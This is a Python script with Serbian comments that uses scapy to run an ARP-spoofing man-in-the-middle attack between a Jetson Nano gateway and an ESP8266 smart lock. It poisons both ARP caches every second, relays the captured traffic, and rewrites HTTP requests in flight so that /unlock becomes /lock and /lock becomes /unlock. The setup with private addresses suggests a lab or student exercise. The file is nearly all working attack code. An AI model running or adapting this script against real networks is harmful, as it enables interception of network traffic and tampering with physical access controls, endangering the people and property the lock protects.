import os
import sys
import time
import threading
import re
import subprocess
from scapy.all import ARP, Ether, IP, TCP, Raw, get_if_hwaddr, conf, sniff, sendp

# --- MREŽNA PODEŠAVANJA ---
VICTIM_IP = "192.168.50.180"    # Jetson Nano Gateway (ruter)[cite: 1]
LOCK_IP   = "192.168.50.102"  # ESP8266 pametna brava[cite: 1]

# Naziv mrežnog interfejsa na Windows-u
IFACE = "Ethernet"

SPOOF_INTERVAL_SEC = 1        # Agresivnije trovanje na svaku 1 sekundu
TAMPER_MODE = True            # True = menja /unlock u /lock u letu[cite: 1]
running = True

def get_mac_from_windows_arp(ip: str) -> str:
    """Čita MAC adresu direktno iz Windows ARP tabele da izbegnemo Npcap bugove"""
    try:
        output = subprocess.check_output("arp -a", shell=True).decode("utf-8", errors="ignore")
        for line in output.splitlines():
            if ip in line:
                parts = line.strip().split()
                if len(parts) >= 2:
                    mac = parts[1].replace("-", ":")
                    if len(mac) == 17 and mac != "ff:ff:ff:ff:ff:ff":
                        return mac
    except Exception:
        pass
    return None

def get_mac(ip: str) -> str:
    mac = get_mac_from_windows_arp(ip)
    if mac:
        return mac
    raise RuntimeError(f"Ne mogu da pronadjem MAC adresu za {ip} u sistemu. Da li si uradio ping na tu adresu?")

def spoof(target_ip: str, target_mac: str, spoof_ip: str):
    attacker_mac = get_if_hwaddr(IFACE)
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=attacker_mac)
    sendp(Ether(dst=target_mac) / packet, iface=IFACE, verbose=False)

def restore(dest_ip: str, dest_mac: str, source_ip: str, source_mac: str):
    packet = ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
    sendp(Ether(dst=dest_mac) / packet, iface=IFACE, count=4, verbose=False)

def poison_loop(victim_ip, victim_mac, lock_ip, lock_mac):
    print("[*] Pokrecem kontinuirano ARP trovanje (Gateway <-> Brava)...")
    while running:
        spoof(victim_ip, victim_mac, lock_ip)   
        spoof(lock_ip, lock_mac, victim_ip)     
        time.sleep(SPOOF_INTERVAL_SEC)

def maybe_tamper(payload: bytes) -> bytes:
    if not TAMPER_MODE:
        return payload
    
    # Fleksibilnija detekcija HTTP zahteva za bravu
    if b"GET /unlock" in payload or b"POST /unlock" in payload:
        print("    [TAMPER] Uhvaćen /unlock! Menjam u /lock...")
        return payload.replace(b"/unlock", b"/lock")
    elif b"GET /lock" in payload or b"POST /lock" in payload:
        print("    [TAMPER] Uhvaćen /lock! Menjam u /unlock...")
        return payload.replace(b"/lock", b"/unlock")
        
    return payload

def relay(pkt, attacker_mac, mac_by_ip):
    if ARP in pkt or IP not in pkt or Ether not in pkt: return
    eth = pkt[Ether]
    if eth.src == attacker_mac: return
    
    dst_ip = pkt[IP].dst
    dst_mac = mac_by_ip.get(dst_ip)
    if dst_mac is None: return

    new_pkt = pkt.copy()
    new_pkt[Ether].src = attacker_mac
    new_pkt[Ether].dst = dst_mac

    if TCP in new_pkt and Raw in new_pkt and pkt[IP].dst == LOCK_IP:
        original = bytes(new_pkt[Raw].load)
        modified = maybe_tamper(original)
        if modified != original:
            new_pkt[Raw].load = modified
            del new_pkt[IP].len
            del new_pkt[IP].chksum
            del new_pkt[TCP].chksum

    sendp(new_pkt, iface=IFACE, verbose=False)

def main():
    global running
    conf.iface = IFACE
    
    print("[*] Osvezavam ARP keš...")
    subprocess.run(f"ping -n 1 {VICTIM_IP}", shell=True, stdout=subprocess.DEVNULL)
    subprocess.run(f"ping -n 1 {LOCK_IP}", shell=True, stdout=subprocess.DEVNULL)
    
    try:
        attacker_mac = get_if_hwaddr(conf.iface)
    except Exception:
        attacker_mac = os.environ["ATTACKER_MAC"]

    print("[*] Skupljam MAC adrese iz sistema...")
    victim_mac = get_mac(VICTIM_IP)
    lock_mac = get_mac(LOCK_IP)
    mac_by_ip = {VICTIM_IP: victim_mac, LOCK_IP: lock_mac}
    
    print(f"[+] Gateway IP: {VICTIM_IP} -> MAC: {victim_mac}")
    print(f"[+] Brava IP:   {LOCK_IP}   -> MAC: {lock_mac}")

    poison_thread = threading.Thread(target=poison_loop, args=(VICTIM_IP, victim_mac, LOCK_IP, lock_mac), daemon=True)
    poison_thread.start()

    print("[*] Pokrecem packet sniffing i relay... (Pritisni Ctrl+C za izlaz)")
    try:
        sniff(iface=IFACE, filter=f"host {VICTIM_IP} and host {LOCK_IP}", prn=lambda pkt: relay(pkt, attacker_mac, mac_by_ip), store=False)
    except KeyboardInterrupt:
        pass
    finally:
        running = False
        print("\n[*] Vracam ARP tabele u normalu...")
        restore(VICTIM_IP, victim_mac, LOCK_IP, lock_mac)
        restore(LOCK_IP, lock_mac, VICTIM_IP, victim_mac)
        print("[+] Gotovo.")

if __name__ == "__main__":
    main()